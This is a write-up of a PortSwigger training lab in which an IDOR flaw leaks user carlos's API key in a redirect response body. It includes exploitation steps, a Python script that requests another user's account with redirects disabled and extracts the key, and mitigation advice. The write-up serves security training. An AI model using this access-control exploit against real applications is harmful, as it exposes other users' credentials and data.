# PortSwigger Lab: User ID controlled by request parameter with data leakage in redirect

## Lab Description
- **Platform:** PortSwigger Web Security Academy
- **Difficulty:** Apprentice
- **Objective:** Obtain the API key for the user `carlos` and submit it as the solution. The lab contains an access control vulnerability where sensitive information is leaked in the body of a redirect response.

## Vulnerability Analysis
The application is vulnerable to horizontal privilege escalation (IDOR) combined with information leakage in redirect responses. The user account page determines which user's data to display based on a client-controlled parameter (`id`) in the URL.

The root cause is twofold:
1. The server does not verify that the requested user ID belongs to the authenticated session user.
2. When the `id` parameter points to a non-existent or unauthorized user, the server issues a redirect (e.g., `302 Found`) back to the login page, but it includes the sensitive data of the requested user in the response body of the redirect before the browser follows it.

An attacker can bypass the redirect (e.g., using a script that disables auto-redirects) and read the leaked data directly from the response body.

## Exploitation Steps
1. Logged in to the application using the provided credentials (`wiener:peter`) and navigated to the account page.
2. Observed the URL contained a user ID parameter (e.g., `/my-account?id=wiener`).
3. Modified the `id` parameter to target the user `carlos` (e.g., `/my-account?id=carlos`).
4. The server responded with a `302 Found` redirect to `/login`, but the response body contained `carlos`'s account data, including the API key.
5. Used a Python script with `requests` (with `allow_redirects=False`) to capture the response body and extract the API key.
6. Submitted the API key to solve the lab.

## Evidence

### Data Leakage in Redirect (Response Body)
![Data Leakage in Redirect](screenshots/05-idor-redirect-leak.png)

### Lab Solved
![Lab Solved](screenshots/06-idor-redirect-solved.png)

### Exploit Script (`exploit_idor_redirect.py`)
```python
import re
import requests

BASE = 'https://0acc00ad046468ca81b920fe004a009d.web-security-academy.net'

s = requests.Session()
login = s.post(BASE + '/login', data={'username': 'wiener', 'password': 'peter'}, allow_redirects=False)
print('login status:', login.status_code)

r = s.get(BASE + '/my-account', params={'id': 'carlos'}, allow_redirects=False)
print('request status:', r.status_code)
print('location:', r.headers.get('Location'))

m = re.search(r'Your API Key is:\s*([A-Za-z0-9]+)', r.text)
if not m:
    print(r.text)
    raise SystemExit('API key not found in redirect body')

key = m.group(1)
print('carlos api key:', key)

sub = s.post(BASE + '/submitSolution', data={'answer': key})
print('submit status:', sub.status_code)
print(sub.text)
```

## Mitigation
To fix this vulnerability, the server must address both issues:
1. **Authorization Check:** The server must verify that the requested user ID belongs to the authenticated session user (or that the session user has permission to access it). Unauthorized requests should be rejected with a `403 Forbidden` response.
2. **Avoid Data Leakage in Redirects:** The server must not include sensitive data in the body of a redirect response. If a redirect is necessary (e.g., to the login page), the response body should be empty or contain only a generic message.